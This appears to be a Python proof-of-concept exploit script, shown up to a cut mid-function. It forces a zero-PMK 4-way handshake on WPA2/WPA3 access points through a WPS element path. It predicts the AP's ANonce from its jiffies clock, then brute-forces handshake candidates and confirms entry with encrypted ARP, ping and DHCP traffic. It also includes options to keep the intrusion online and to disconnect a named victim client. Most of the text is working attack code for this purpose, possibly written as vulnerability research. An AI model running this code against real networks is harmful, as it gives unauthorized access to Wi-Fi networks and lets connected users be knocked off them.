#!/usr/bin/env python3
"""Complete the WPS-element-path 4-way handshake with PMK = 32 zero bytes, without router access.

The vulnerable record has AA = SPA = 00:00:00:00:00:00 and an all-zero PMK. The access point does not transmit
message 1 on this path and drops message 3, so the ANonce must be predicted and success must be inferred from a
frame encrypted with the resulting pairwise key.

Clock sources (in order):
  1  an ordinary message 1 from a PSK association or a legitimate client. Its ANonce is
     GenRandom(network BSSID, tick), so it calibrates the AP's jiffies without root.
  2  the target beacon TSF plus --boot-to-bss (the model-specific boot-to-BSS-start delay).
     This is valid only if Wi-Fi was not restarted separately; use --clock-uptime or --clock-offset otherwise.

GenRandom reads jiffies in every one of its 32 rounds. A candidate is (tick, slip_round): rounds before
slip_round use tick and rounds from slip_round onward use tick + 1. Every candidate gets its own M2/M4 pair.
The AP regenerates the ANonce and increments the replay counter on every message-1 retry, so candidates are sent
in five one-second nonce phases with phase-specific replay counters. After each pair the script sends repeated
CCMP-encrypted ARP requests and accepts only a reply whose CCMP MIC verifies under that candidate's PTK. The AP
installs the key some tens of milliseconds after message 4 arrives, so each candidate is probed again after later
groups (--reprobe). After a verified ARP reply the script sends three encrypted ICMP echo requests to the AP's LAN
address and verifies the replies the same way (--no-ping skips this), then requests a DHCP lease over the same
encrypted session and verifies the ACK (--no-dhcp skips this). The DHCP request carries a host name
(--dhcp-hostname), so the lease is listed under that name in the router's client list. --hold keeps the session
online afterwards: periodic encrypted ARP and ICMP traffic from the leased address, and answers to the router's own
unicast ARP and ICMP echo requests, until the time runs out or Ctrl-C.

Target forms. Default: WPA3-SAE only; the refused primer is RSN{SAE, capabilities 0}. --mixed-mode (WPA2/WPA3
transition) and --wpa2 (WPA2-PSK only, PMF capable but not required) use the primer RSN{PSK,SAE, capabilities 0}:
the PSK suite overlaps the network, the SAE bit enters the record with it, and SAE without MFPC is refused (status
31) with both bits left behind. The handshake then runs as for SAE in all three forms (key descriptor version 0,
SHA-256 KDF, AES-CMAC). On a WPA2-PSK network the AP sends an ordinary message 1 to any station that associates
with RSN{PSK}, so with --clock-join no legitimate client is needed for the clock.
"""
import heapq, os, struct, sys, time
import os as _os, sys as _sys; _sys.path.insert(0, _os.path.dirname(_os.path.abspath(__file__)))
from mtkpoc import dot11 as d, air as A, crypto as C

Z6, Z32 = bytes(6), bytes(32)
INITIAL_JIFFIES = 0xfffedb08
HZ = 250
DEFAULT_CLOCK_WINDOW = 60 * HZ
DEFAULT_BOOT_TO_BSS = 16.824
DEFAULT_SEARCH_MARGIN_SECONDS = 365 * 86400
DEFAULT_PREDICT_WINDOW = 40
DEFAULT_BURST = 128
DEFAULT_RETRIES = 4
DEFAULT_RETRY_PHASES = 5
DEFAULT_MAX_CANDIDATES = DEFAULT_RETRIES * DEFAULT_RETRY_PHASES * DEFAULT_BURST
PARALLEL_TICK_THRESHOLD = 100000
SEARCH_CHUNK_MIN_TICKS = 256
SEARCH_CHUNK_TICKS = 65536


def random_sta():
    """Fresh locally administered unicast address, avoiding state left by earlier proofs."""
    return '02:00:00:%02x:%02x:%02x' % tuple(os.urandom(3))


def ip_bytes(s):
    try:
        parts = s.split('.')
        if len(parts) != 4: raise ValueError
        return bytes(int(x) for x in parts)
    except ValueError:
        raise SystemExit('bad IPv4 address: %s' % s)


def add_args(p):
    p.add_argument('--clock-bssid', help='BSSID of the ordinary M1 donor (default: --bssid)')
    p.add_argument('--clock-ssid', help='SSID used by --clock-join (default: --ssid)')
    p.add_argument('--clock-sta', default=random_sta(), help='station used by --clock-join (default %(default)s)')
    p.add_argument('--clock-join', action='store_true', help='actively associate to a WPA2-PSK donor to obtain message 1')
    p.add_argument('--clock-timeout', type=float, default=15.0,
                   help='seconds to wait for an ordinary M1; 0 uses only the beacon TSF/uptime clock')
    p.add_argument('--clock-window', type=int, default=DEFAULT_CLOCK_WINDOW,
                   help='initial M1 clock-search radius in ticks (default %(default)s = 60 s; offsets 0,-1,+1,...)')
    p.add_argument('--no-clock-exhaustive', action='store_true',
                   help='stop after the initial window instead of continuing through the remaining tick range')
    p.add_argument('--clock-max-tick', type=int,
                   help='upper bound for the exhaustive M1 search (default: latest coarse tick + a one-year margin)')
    p.add_argument('--clock-workers', type=int, default=min(4, os.cpu_count() or 1),
                   help='worker processes for a large exhaustive search (default %(default)s)')
    p.add_argument('--jiffies-bits', type=int, choices=(32, 64), default=64,
                   help='width of the AP jiffies counter (default %(default)s)')
    p.add_argument('--mixed-mode', action='store_true',
                   help='target is WPA2-PSK/WPA3-SAE transition mode; use a {PSK,SAE} residue-leaving primer')
    p.add_argument('--wpa2', action='store_true',
                   help='target is WPA2-PSK only (PMF capable, not required); uses the same {PSK,SAE} primer as '
                        '--mixed-mode. The AP then derives keys as for SAE (SHA-256 KDF, AES-CMAC MIC)')
    p.add_argument('--predict-window', type=int, default=DEFAULT_PREDICT_WINDOW,
                   help='M2/M4 no-slip tick-search radius around the prediction (default %(default)s)')
    p.add_argument('--boot-to-bss', type=float, default=DEFAULT_BOOT_TO_BSS,
                   help='model-specific seconds from boot to BSS start (default %(default)s)')
    p.add_argument('--clock-uptime', type=float,
                   help='known AP uptime in seconds at script start; uses uptime instead of beacon TSF for the coarse clock')
    p.add_argument('--clock-offset', type=int, default=0, help='signed tick correction added to the coarse clock')
    p.add_argument('--hz', type=float, default=HZ, help='AP jiffies per second (default %(default)s)')
    p.add_argument('--initial-jiffies', type=lambda x: int(x, 0), default=INITIAL_JIFFIES,
                   help='Linux INITIAL_JIFFIES on the AP (default %#x)' % INITIAL_JIFFIES)
    p.add_argument('--arp', nargs=2, metavar=('SENDER_IP', 'TARGET_IP'),
                   help='unused LAN address and the AP LAN address used for the encrypted confirmation probe')
    p.add_argument('--retries', type=int, default=DEFAULT_RETRIES,
                   help='maximum association attempts (default %(default)s)')
    p.add_argument('--retry-phases', type=int, default=DEFAULT_RETRY_PHASES,
                   help='nonce phases per association, using the AP\'s five message-1 transmissions (default %(default)s)')
    p.add_argument('--retry-interval', type=float, default=1.0,
                   help='seconds between the AP\'s message-1 retries (default %(default)s)')
    p.add_argument('--phase-guard', type=float, default=0.08,
                   help='delay after a retry nonce before sending its candidates (default %(default)s s)')
    p.add_argument('--burst', type=int, default=DEFAULT_BURST,
                   help='candidate pairs per nonce phase, no-slip candidates first (default %(default)s)')
    p.add_argument('--max-candidates', type=int, default=DEFAULT_MAX_CANDIDATES,
                   help='hard cap on M2/M4 pairs per run (default %(default)s)')
    p.add_argument('--probe-timeout', type=float, default=0.6,
                   help='seconds a candidate remains eligible for an encrypted ARP reply after its latest probe '
                        '(default %(default)s)')
    p.add_argument('--reprobe', default='1,3',
                   help='re-send one probe for the candidates of these earlier groups after each group, as group '
                        'lags (default %(default)s; empty disables). The AP installs the key tens of milliseconds '
                        'after message 4 arrives, so the first probes of the matching candidate are usually too early')
    p.add_argument('--poll-interval', type=float, default=0.001,
                   help='reply polling interval while sending a candidate group (default %(default)s)')
    p.add_argument('--pipeline', type=int, default=8,
                   help='candidates sent per injector process and polling round (default %(default)s)')
    p.add_argument('--probe-repeats', type=int, default=2,
                   help='encrypted ARP probes per candidate, with distinct PNs (default %(default)s)')
    p.add_argument('--m4-delay', type=float, default=0.005,
                   help='delay between the message-2 and message-4 batches (default %(default)s s)')
    p.add_argument('--probe-delay', type=float, default=0.002,
                   help='delay between the message-4 batch and its confirmation probes (default %(default)s s)')
    p.add_argument('--start-settle', type=float, default=0.5,
                   help='delay after the accepted association before EAPOL-Start (default %(default)s s)')
    p.add_argument('--start-repeats', type=int, default=2,
                   help='EAPOL-Start transmissions before the candidate phases (default %(default)s)')
    p.add_argument('--start-gap', type=float, default=0.05,
                   help='delay between repeated EAPOL-Start frames (default %(default)s s)')
    p.add_argument('--start-delay', type=float, default=0.001, help='estimated EAPOL-Start-to-GenRandom delay')
    p.add_argument('--no-ping', action='store_true',
                   help='do not ping the AP LAN address over the confirmed session')
    p.add_argument('--no-dhcp', action='store_true',
                   help='do not request a DHCP lease after the ARP/ICMP confirmation')
    p.add_argument('--dhcp-timeout', type=float, default=2.0,
                   help='seconds to wait for each DHCP offer/ACK (default %(default)s)')
    p.add_argument('--dhcp-retries', type=int, default=3,
                   help='DHCP discover/request transmissions (default %(default)s)')
    p.add_argument('--dhcp-hostname', default='this-shouldnt-happen',
                   help='host name sent in DHCP option 12; the router lists the lease under it '
                        '(default %(default)s; empty sends none)')
    p.add_argument('--hold', type=float, default=0.0,
                   help='after the lease, keep the session online this many seconds so the client stays listed '
                        'as online in the router UI (default %(default)s; "inf" holds until Ctrl-C)')
    p.add_argument('--hold-interval', type=float, default=2.0,
                   help='seconds between keep-alive ARP/ICMP frames during --hold (default %(default)s)')
    p.add_argument('--four-address', metavar='VICTIM',
                   help='after the session is confirmed, send protected 4-address data '
                        'frames whose Address 4 is this connected client, then watch for the access point '
                        'disconnecting it. The first frame is expected to switch this session to 4-address mode; '
                        'a later one reaches the delete')
    p.add_argument('--four-address-count', type=int, default=3, metavar='N',
                   help='4-address frames to send (default %(default)s)')
    p.add_argument('--four-address-gap', type=float, default=0.5, metavar='S',
                   help='seconds between 4-address frames (default %(default)s)')
    p.add_argument('--no-slip', action='store_true', help='do not model a jiffies rollover inside GenRandom')
    p.set_defaults(inject_rate=12)                  # 6 Mbit/s: enough airtime margin for a phase


def tick_offsets(window):
    yield 0
    for n in range(1, window + 1):
        yield -n
        yield n


class OffsetTicks:
    """Re-iterable tick offsets around center, clipped to the valid search interval."""
    def __init__(self, center, window, max_tick=None, bits=64):
        self.center, self.window, self.max_tick, self.bits = center, window, max_tick, bits

    def __iter__(self):
        for offset in tick_offsets(self.window):
            raw = self.center + offset
            if self.bits == 64:
                if raw < 0: continue
                tick = raw
            else:
                tick = raw & 0xffffffff
            if self.max_tick is not None and tick > self.max_tick: continue
            yield tick

    @property
    def count(self):
        if self.max_tick is not None and self.max_tick < 0: return 0
        if self.max_tick is None:
            if self.bits == 64:
                lo, hi = max(0, self.center - self.window), self.center + self.window
                return max(0, hi - lo + 1)
            return min(2 * self.window + 1, 1 << self.bits)
        return offset_tick_ranges(self.center, self.window, self.max_tick, self.bits).count


class TickRanges:
    """Re-iterable union of half-open ranges, without materializing billions of ticks."""
    def __init__(self, *ranges):
        self.ranges = tuple((start, stop) for start, stop in ranges if stop > start)

    def __iter__(self):
        for start, stop in self.ranges:
            yield from range(start, stop)

    @property
    def count(self):
        return sum(stop - start for start, stop in self.ranges)


def estimate_tick(air, bssid, a, at_mono):
    """Coarse AP jiffies at a local monotonic time, from uptime or beacon TSF."""
    bits = getattr(a, 'jiffies_bits', 64)
    if a.clock_uptime is not None:
        tick = a.initial_jiffies + (a.clock_uptime + at_mono - a.start_mono) * a.hz
    else:
        info = air.beacon_info.get(bssid) or air.beacon_info.get(air.bssid)
        if not info: return None
        beacon_mono, _, tsf = info
        tick = a.initial_jiffies + (a.boot_to_bss + tsf / 1e6 + at_mono - beacon_mono) * a.hz
    return (int(tick) + a.clock_offset) & ((1 << bits) - 1)


def search_ticks(mac, nonce, ticks, include_slips, bits=64):
    """Search a re-iterable tick collection: no-slip first, then all one-slip candidates."""
    if include_slips and iter(ticks) is ticks:
        for tick in ticks:
            if tick < 0: continue
            for slip, candidate in C.gen_random_candidates(mac, tick, bits=bits):
                if candidate != nonce: continue
                if slip is None: return tick, None
                if slip == 0: return (tick + 1) & ((1 << bits) - 1), None
                return tick, slip
        return None
    for tick in ticks:
        if tick >= 0 and C.gen_random(mac, tick, bits=bits) == nonce: return tick, None
    if include_slips:
        for tick in ticks:
            if tick < 0: continue
            for slip, candidate in C.gen_random_candidates(mac, tick, bits=bits)[1:]:
                if candidate == nonce:
                    if slip == 0: return (tick + 1) & ((1 << bits) - 1), None
                    return tick, slip
    return None


def _merge_ranges(ranges):
    merged = []
    for start, stop in sorted(ranges):
        if merged and start <= merged[-1][1]:
            merged[-1] = (merged[-1][0], max(merged[-1][1], stop))
        else:
            merged.append((start, stop))
    return merged


def offset_tick_ranges(center, window, max_tick, bits=64):
    """Half-open ranges covered by offsets around center, including 32-bit wraparound."""
    if max_tick < 0: return TickRanges()
    limit = max_tick + 1
    if bits == 64:
        lo, hi = max(0, center - window), min(max_tick, center + window)
        return TickRanges((lo, hi + 1)) if lo <= hi else TickRanges()
    modulus = 1 << bits
    mask = modulus - 1
    center &= mask
    lo, hi = center - window, center + window
    if hi - lo + 1 >= modulus:
        return TickRanges((0, limit))
    covered = []
    for wrap in range(lo // modulus, hi // modulus + 1):
        start, stop = max(lo, wrap * modulus), min(hi, (wrap + 1) * modulus - 1)
        if start <= stop:
            covered.append((start % modulus, stop % modulus + 1))
    covered = [(start, min(stop, limit)) for start, stop in _merge_ranges(covered) if start < limit]
    return TickRanges(*covered)


def remaining_tick_ranges(center, window, max_tick, bits=64):
    """The part of [0, max_tick] not covered by the initial offset window."""
    if max_tick < 0: return TickRanges()
    covered = offset_tick_ranges(center, window, max_tick, bits).ranges
    remaining, pos = [], 0
    for start, stop in covered:
        if start > pos: remaining.append((pos, start))
        pos = max(pos, stop)
    if pos < max_tick + 1: remaining.append((pos, max_tick + 1))
    return TickRanges(*remaining)


def _range_chunks(start, stop, center):
    """Growing contiguous chunks from one range, starting at the end nearest center."""
    chunk = min(SEARCH_CHUNK_MIN_TICKS, SEARCH_CHUNK_TICKS)
    if stop <= center:
        hi = stop
        while hi > start:
            lo = max(start, hi - chunk)
            yield lo, hi
            hi = lo
            chunk = min(SEARCH_CHUNK_TICKS, chunk * 2)
    else:
        lo = start
        while lo < stop:
            hi = min(stop, lo + chunk)
            yield lo, hi
            lo = hi
            chunk = min(SEARCH_CHUNK_TICKS, chunk * 2)


def _search_tasks(mac, nonce, ranges, bits, include_slips, center=None):
    if center is None:
        for start, stop in ranges.ranges:
            for lo in range(start, stop, SEARCH_CHUNK_TICKS):
                yield mac, nonce, lo, min(stop, lo + SEARCH_CHUNK_TICKS), bits, include_slips
        return
    iterators = []
    for start, stop in ranges.ranges:
        if start < center < stop:
            iterators.append(iter(_range_chunks(start, center, center)))
            iterators.append(iter(_range_chunks(center, stop, center)))
        else:
            iterators.append(iter(_range_chunks(start, stop, center)))
    heap = []
    for index, chunks in enumerate(iterators):
        try:
            lo, hi = next(chunks)
        except StopIteration:
            continue
        distance = 0 if lo <= center < hi else min(abs(center - lo), abs(center - (hi - 1)))
        heap.append((distance, index, lo, hi))
    heapq.heapify(heap)
    while heap:
        _, index, lo, hi = heapq.heappop(heap)
        yield mac, nonce, lo, hi, bits, include_slips
        try:
            next_lo, next_hi = next(iterators[index])
        except StopIteration:
            continue
        distance = 0 if next_lo <= center < next_hi else min(
            abs(center - next_lo), abs(center - (next_hi - 1)))
        heapq.heappush(heap, (distance, index, next_lo, next_hi))


def search_ranges_ordered(mac, nonce, ranges, include_slips, bits, center):
    """Search the complement nearest-first, preserving no-slip-before-slip order."""
    for slips in [False] + ([True] if include_slips else []):
        for task in _search_tasks(mac, nonce, ranges, bits, slips, center):
            found, _, _ = C.gen_random_search_range(task)
            if found: return found
    return None


def search_ranges_parallel(mac, nonce, ranges, include_slips, bits, workers, center):
    """Search a large TickRanges nearest-first in workers, with no-slip before slip candidates."""
    import multiprocessing as mp
    phases = [False] + ([True] if include_slips else [])
    try:
        ctx = mp.get_context('spawn')
        for slips in phases:
            tasks = _search_tasks(mac, nonce, ranges, bits, slips, center)
            done, started = 0, time.monotonic()
            pool = ctx.Pool(processes=workers)
            try:
                for found, start, stop in pool.imap_unordered(C.gen_random_search_range, tasks, chunksize=1):
                    done += stop - start
                    if found:
                        pool.terminate(); pool.join()
                        return found
                    if time.monotonic() - started >= 5:
                        A.say('clock: exhaustive %s search: %d/%d ticks' % (
                            'slip' if slips else 'no-slip', done, ranges.count))
                        started = time.monotonic()
                pool.close(); pool.join()
            except BaseException:
                pool.terminate(); pool.join()
                raise
    except (OSError, ImportError, ValueError) as e:
        A.say('clock: worker processes unavailable (%s); continuing in this process' % e)
        return search_ranges_ordered(mac, nonce, ranges, include_slips, bits, center)
    return None


def find_clock(mac, nonce, center, window, include_slips, max_tick=None, bits=64, workers=1):
    """Recover (tick, slip_round) from an ordinary M1 ANonce.

    The first pass expands from zero offset to `window`. Unless `max_tick` is None, the search then
    continues over the unsearched part of [0, max_tick] instead of giving up. HMAC key pads are
    precomputed in crypto.py; candidate work is shared between rollover positions. Large fallback
    ranges are searched in worker processes when requested.
    """
    if max_tick is not None:
        max_tick = min(max_tick, (1 << bits) - 1)
    ticks = OffsetTicks(center, window, max_tick, bits=bits)
    found = search_ticks(mac, nonce, ticks, include_slips, bits=bits)
    if found or max_tick is None: return found
    remaining = remaining_tick_ranges(center, window, max_tick, bits=bits)
    if not remaining.ranges: return None
    parallel = workers > 1 and remaining.count >= PARALLEL_TICK_THRESHOLD
    A.say('clock: initial window missed; continuing nearest-first through %d remaining ticks with %d worker%s' % (
        remaining.count, workers if parallel else 1, '' if not parallel or workers == 1 else 's'))
    if parallel:
        return search_ranges_parallel(mac, nonce, remaining, include_slips, bits, workers, center)
    return search_ranges_ordered(mac, nonce, remaining, include_slips, bits, center)


def candidate_list(mac, center, window, include_slips, cap, bits=64, slip_tick=None):
    """Ordered, nonce-deduplicated (tick, slip, ANonce) candidates around center.

    No-slip candidates for the whole tick window come first: they are by far the most likely, and putting them
    together makes a one-tick clock-estimate error cheap. Rollover candidates follow, grouped by tick; slip_tick
    selects the first rollover group so successive nonce phases can cover different likely ticks without delaying
    the no-slip set. Rollover nonces are generated lazily, which matters when cap is close to the no-slip count.
    """
    seen, out = set(), []
    if cap < 1: return out
    if bits == 64:
        ticks = [center + offset for offset in tick_offsets(window) if center + offset >= 0]
    else:
        ticks = [(center + offset) & 0xffffffff for offset in tick_offsets(window)]
    for tick in ticks:
        nonce = C.gen_random(mac, tick, bits=bits)
        if nonce in seen: continue
        seen.add(nonce); out.append((tick, None, nonce))
        if len(out) >= cap: return out
    if not include_slips: return out
    if slip_tick is not None and slip_tick in ticks:
        slip_ticks = [slip_tick] + [tick for tick in ticks if tick != slip_tick]
    else:
        slip_ticks = ticks
    for tick in slip_ticks:
        for slip, nonce in C.gen_random_candidates(mac, tick, bits=bits)[1:]:
            if nonce in seen: continue
            seen.add(nonce); out.append((tick, slip, nonce))
            if len(out) >= cap: return out
    return out


def wait_m1(air, clock_bssid, timeout):
    def pred(p):
        if p[10:16] != clock_bssid: return None
        k = d.eapol_key_of(p)
        return k if k and k['info'] & 0x0188 == 0x0088 else None
    p, k, t = air.wait_timed(pred, timeout)
    return None if p is None else (k, t, p[4:10])


def get_clock_m1(air, a, clock_bssid, clock_sta):
    if a.clock_join:
        air.allow_tx(clock_bssid)
        ssid = (a.clock_ssid or a.ssid).encode()
        A.say('clock: active PSK association to %s as %s' % (d.macs(clock_bssid), d.macs(clock_sta)))
        A.say('clock: authentication status', A.open_auth(air, clock_sta, seq=0x10, bssid=clock_bssid))
        r = A.associate(air, clock_sta, ssid, d.rsn(d.AKM_PSK, 0) + d.TAIL, seq=0x11,
                        what='clock donor association', bssid=clock_bssid)
        A.say('clock: donor association', 'no response' if r is None else 'status %d AID %d' % r)
    m1 = wait_m1(air, clock_bssid, a.clock_timeout)
    if a.clock_join:
        air.send(d.deauth(clock_bssid, clock_sta), 'clock donor deauthentication (clean-up)', bssid=clock_bssid)
    return m1


def association_chain(air, sta, ssid, r2, r3, primer_what='association RSN{SAE, caps 0}'):
    A.say('authentication status', A.open_auth(air, sta, seq=5))
    a2 = A.associate(air, sta, ssid, r2, seq=6, what=primer_what)
    A.say('%s:' % primer_what, a2)
    if not a2 or a2[0] == 0: return a2, None
    a3 = A.associate(air, sta, ssid, r3 + d.WSC_LONG, seq=7,
                     what='association RSN{SAE, PMF} + WPS', want=lambda r: r[0] == 0)
    A.say('association RSN{SAE, PMF} + WPS:', a3)
    return a2, a3


def arp_frame(air, sta, tk, sender_ip, target_ip, dst_mac, seq, pn):
    plain = bytes.fromhex('aaaa03000000') + b'\x08\x06' + d.arp_payload(sta, sender_ip, target_ip)
    header = d.hdr(0x4108, air.bssid, sta, dst_mac, seq)
    return header + C.ccmp_encrypt(tk, header, plain, pn=pn)


def probe_frame(air, sta, tk, sender_ip, target_ip, seq, pn=1):
    return arp_frame(air, sta, tk, sender_ip, target_ip, b'\xff' * 6, seq, pn)


def arp_reply_payload(sta, sender_ip, target_mac, target_ip):
    return bytes.fromhex('0001080006040002') + sta + sender_ip + target_mac + target_ip


def parse_arp(plain):
    """Parse a decrypted Ethernet/LLC ARP payload, or return None."""
    if not plain or len(plain) < 8 + 28 or plain[:8] != bytes.fromhex('aaaa03000000') + b'\x08\x06':
        return None
    arp = plain[8:]
    if arp[0:2] != b'\x00\x01' or arp[2:4] != b'\x08\x00' or arp[4:6] != b'\x06\x04': return None
    return dict(op=struct.unpack('>H', arp[6:8])[0], sha=arp[8:14], spa=arp[14:18],
                tha=arp[18:24], tpa=arp[24:28])


def valid_arp_reply(plain, sender_ip, target_ip):
    if not plain or len(plain) < 36 or plain[:6] != b'\xaa\xaa\x03\x00\x00\x00' or plain[6:8] != b'\x08\x06':
        return False
    arp = plain[8:]
    return (arp[0:2] == b'\x00\x01' and arp[2:4] == b'\x08\x00' and arp[6:8] == b'\x00\x02'
            and arp[14:18] == target_ip and arp[24:28] == sender_ip)


def inet_checksum(data):
    if len(data) & 1: data += b'\0'
    total = sum(struct.unpack('>%dH' % (len(data) // 2), data))
    while total >> 16: total = (total & 0xffff) + (total >> 16)
    return (~total) & 0xffff


PING_PAYLOAD = b'ADV-02 zero-PMK session'


def icmp_packet(src_ip, dst_ip, ident, icmp_seq, payload, reply=False):
    icmp = struct.pack('>BBHHH', 0 if reply else 8, 0, 0, ident, icmp_seq) + payload
    icmp = icmp[:2] + struct.pack('>H', inet_checksum(icmp)) + icmp[4:]
    ip = struct.pack('>BBHHHBBH', 0x45, 0, 20 + len(icmp), ident, 0, 64, 1, 0) + src_ip + dst_ip
    ip = ip[:10] + struct.pack('>H', inet_checksum(ip)) + ip[12:]
    return ip + icmp


def icmp_frame(air, sta, tk, dst_mac, src_ip, dst_ip, seq, pn, ident, icmp_seq, payload, reply=False):
    plain = bytes.fromhex('aaaa03000000') + b'\x08\x00' + icmp_packet(src_ip, dst_ip, ident, icmp_seq, payload, reply)
    header = d.hdr(0x4108, air.bssid, sta, dst_mac, seq)
    return header + C.ccmp_encrypt(tk, header, plain, pn=pn)


def ping_frame(air, sta, tk, dst_mac, sender_ip, target_ip, seq, pn, ident, icmp_seq):
    """One CCMP-encrypted ICMP echo request to the AP's LAN address."""
    return icmp_frame(air, sta, tk, dst_mac, sender_ip, target_ip, seq, pn, ident, icmp_seq, PING_PAYLOAD)


def parse_icmp(plain):
    """Parse a decrypted ICMP/IP packet, or return None."""
    if not plain or len(plain) < 8 + 20 + 8: return None
    if plain[:8] != bytes.fromhex('aaaa03000000') + b'\x08\x00': return None
    ip = plain[8:]
    if ip[0] >> 4 != 4: return None
    ihl = (ip[0] & 0x0f) * 4
    if ihl < 20 or len(ip) < ihl + 8 or ip[9] != 1: return None
    total = struct.unpack('>H', ip[2:4])[0]
    if total < ihl + 8 or len(ip) < total: return None
    icmp = ip[ihl:total]
    if len(icmp) < 8 or inet_checksum(icmp) != 0: return None
    return dict(src_ip=ip[12:16], dst_ip=ip[16:20], type=icmp[0], code=icmp[1],
                ident=struct.unpack('>H', icmp[4:6])[0], seq=struct.unpack('>H', icmp[6:8])[0],
                payload=icmp[8:])


def valid_ping_reply(plain, sender_ip, target_ip, ident, icmp_seq):
    if not plain or len(plain) < 36 or plain[:8] != b'\xaa\xaa\x03\x00\x00\x00\x08\x00': return False
    ip = plain[8:]
    ihl = (ip[0] & 0x0f) * 4
    if ip[0] >> 4 != 4 or ip[9] != 1 or ip[12:16] != target_ip or ip[16:20] != sender_ip: return False
    icmp = ip[ihl:struct.unpack('>H', ip[2:4])[0]]
    return (len(icmp) >= 8 and icmp[0] == 0 and struct.unpack('>HH', icmp[4:8]) == (ident, icmp_seq)
            and icmp[8:] == PING_PAYLOAD and inet_checksum(icmp) == 0)


def ping_ap(air, sta, entry, arp_plain, sender_ip, target_ip, seq, count=3, timeout=0.5):
    """After the ARP confirmation: encrypted ICMP echo to the AP, reply verified under the same pairwise key.

    Returns (replies, seq). The destination MAC is the sender hardware address of the verified ARP reply.
    """
    dst_mac = arp_plain[16:22]
    ident, replies = struct.unpack('>H', os.urandom(2))[0], 0
    for n in range(1, count + 1):
        seq = (seq + 1) & 0xfff
        entry['pn'] += 1
        sent = time.monotonic()
        air.send(ping_frame(air, sta, entry['tk'], dst_mac, sender_ip, target_ip, seq, entry['pn'], ident, n),
                 'CCMP ICMP echo request')

        def pred(p, n=n):
            if p[4:10] != sta or p[10:16] != air.bssid: return None
            if p[0] & 0x0c != 0x08 or not p[1] & 0x40: return None
            return valid_ping_reply(C.ccmp_decrypt(entry['tk'], p), sender_ip, target_ip, ident, n) or None
        _, ok, at = air.wait_timed(pred, timeout, since=sent)
        if ok:
            replies += 1
            A.say('ping %d/%d: encrypted echo reply from %s (%s) in %.1f ms' % (
                n, count, '.'.join(map(str, target_ip)), d.macs(dst_mac), (at - sent) * 1000))
        else:
            A.say('ping %d/%d: no verified echo reply within %.1f s' % (n, count, timeout))
    return replies, seq


DHCP_MAGIC = b'\x63\x82\x53\x63'


def ip_str(value):
    return '.'.join(str(x) for x in value) if value else '?'


def ipv4_udp_packet(src_ip, dst_ip, sport, dport, payload, ident):
    """IPv4/UDP packet with checksums, suitable for the payload of an 802.11 data frame."""
    udp = struct.pack('>HHHH', sport, dport, 8 + len(payload), 0) + payload
    pseudo = src_ip + dst_ip + struct.pack('>BBH', 0, 17, len(udp))
    checksum = inet_checksum(pseudo + udp)
    if checksum == 0: checksum = 0xffff
    udp = udp[:6] + struct.pack('>H', checksum) + udp[8:]
    ip = struct.pack('>BBHHHBBH', 0x45, 0, 20 + len(udp), ident & 0xffff, 0, 64, 17, 0) + src_ip + dst_ip
    ip = ip[:10] + struct.pack('>H', inet_checksum(ip)) + ip[12:]
    return ip + udp


def dhcp_packet(sta, xid, msg_type, requested_ip=None, server_id=None, hostname=b''):
    """DHCPDISCOVER/DHCPREQUEST with the broadcast flag clear, so the server can unicast its reply.

    Message 3, and therefore the GTK, is not delivered on this path. A group-addressed DHCP reply would be
    encrypted with that GTK, so the client asks the server to reply to its unicast MAC instead.
    """
    if isinstance(hostname, str): hostname = hostname.encode('utf-8', 'replace')
    if len(hostname) > 255: raise ValueError('DHCP host name must be at most 255 bytes')
    options = bytearray([53, 1, msg_type, 61, 7, 1]) + sta
    params = bytes([1, 3, 6, 15, 28, 51, 54])
    options += bytes([55, len(params)]) + params
    if requested_ip is not None: options += bytes([50, 4]) + requested_ip
    if server_id is not None: options += bytes([54, 4]) + server_id
    if hostname: options += bytes([12, len(hostname)]) + hostname
    options.append(255)
    bootp = (struct.pack('>BBBB', 1, 1, 6, 0) + struct.pack('>IHH', xid, 0, 0) + bytes(16)
             + sta.ljust(16, b'\0') + bytes(64) + bytes(128) + DHCP_MAGIC + bytes(options))
    return bootp.ljust(300, b'\0')


def dhcp_frame(air, sta, tk, payload, seq, pn, ident):
    """CCMP-encrypted 802.11 frame carrying one broadcast DHCP client packet."""
    ip = ipv4_udp_packet(bytes(4), b'\xff' * 4, 68, 67, payload, ident)
    plain = bytes.fromhex('aaaa03000000') + b'\x08\x00' + ip
    header = d.hdr(0x4108, air.bssid, sta, b'\xff' * 6, seq)
    return header + C.ccmp_encrypt(tk, header, plain, pn=pn)


def parse_dhcp(plain):
    """Parse a decrypted DHCP server packet, or return None."""
    if not plain or len(plain) < 8 + 20 + 8 + 240: return None
    if plain[:8] != bytes.fromhex('aaaa03000000') + b'\x08\x00': return None
    ip = plain[8:]
    if ip[0] >> 4 != 4: return None
    ihl = (ip[0] & 0x0f) * 4
    if ihl < 20 or len(ip) < ihl + 8 or ip[9] != 17: return None
    total = struct.unpack('>H', ip[2:4])[0]
    if total < ihl + 8 or len(ip) < total: return None
    udp = ip[ihl:total]
    sport, dport, ulen = struct.unpack('>HHH', udp[:6])
    if (sport, dport) != (67, 68) or ulen < 8 or ihl + ulen > total: return None
    bootp = udp[8:ulen]
    if len(bootp) < 240 or bootp[0] != 2 or bootp[1] != 1 or bootp[2] != 6: return None
    if bootp[236:240] != DHCP_MAGIC: return None
    options = {}
    i = 240
    while i < len(bootp):
        code = bootp[i]; i += 1
        if code == 0: continue
        if code == 255: break
        if i >= len(bootp): break
        length = bootp[i]; i += 1
        if i + length > len(bootp): break
        options.setdefault(code, []).append(bootp[i:i + length]); i += length

    def option_ip(code):
        value = options.get(code, [None])[0]
        return value[:4] if value and len(value) >= 4 else None
    msg_type = options.get(53, [b'\0'])[0]
    if not msg_type: return None
    lease = options.get(51, [None])[0]
    dns_raw = b''.join(options.get(6, []))
    return dict(
        xid=struct.unpack('>I', bootp[4:8])[0], type=msg_type[0], yiaddr=bootp[16:20],
        chaddr=bootp[28:34], src_ip=ip[12:16], server=option_ip(54),
        lease=struct.unpack('>I', lease[:4])[0] if lease and len(lease) >= 4 else None,
        subnet=option_ip(1), router=option_ip(3),
        dns=[dns_raw[i:i + 4] for i in range(0, len(dns_raw) - 3, 4)])


def dhcp_wait(air, sta, tk, xid, types, timeout):
    def pred(p):
        if p[4:10] != sta or p[10:16] != air.bssid: return None
        if p[0] & 0x0c != 0x08 or not p[1] & 0x40: return None
        answer = parse_dhcp(C.ccmp_decrypt(tk, p))
        if answer and answer['xid'] == xid and answer['type'] in types and answer['chaddr'] == sta:
            return answer
        return None
    _, answer, _ = air.wait_timed(pred, timeout)
    return answer


def dhcp_lease(air, sta, entry, seq, timeout=2.0, retries=3, hostname=b''):
